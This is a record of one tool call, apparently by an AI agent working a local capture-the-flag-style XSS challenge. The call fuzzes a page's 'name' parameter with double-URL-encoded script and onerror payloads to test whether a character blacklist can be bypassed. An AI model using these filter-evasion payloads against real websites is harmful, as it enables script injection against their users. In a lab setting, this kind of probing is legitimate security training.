# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"检测服务端是否对 name 做二次 URL 解码，从而用 %28/%3C 绕过逐字符黑名单","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"fuzztag":true,"keyword":"alert","max-body-size":1200,"max-requests":8,"query":{"name":"{{params(p)}}"},"regexp-match":"alert\\(|success_star|Congratulations|flag","timeout":10,"url":"http://127.0.0.1:33076/page","variables":{"p":["alert%28'XSS'%29","x\" onerror=alert%28'XSS'%29 x=\"","%3Cscript%3Ealert%28'XSS'%29%3C%2Fscript%3E","x\" onerror=%61lert%28'XSS'%29 x=\""]}},"identifier":"double_decode_probe"}
```

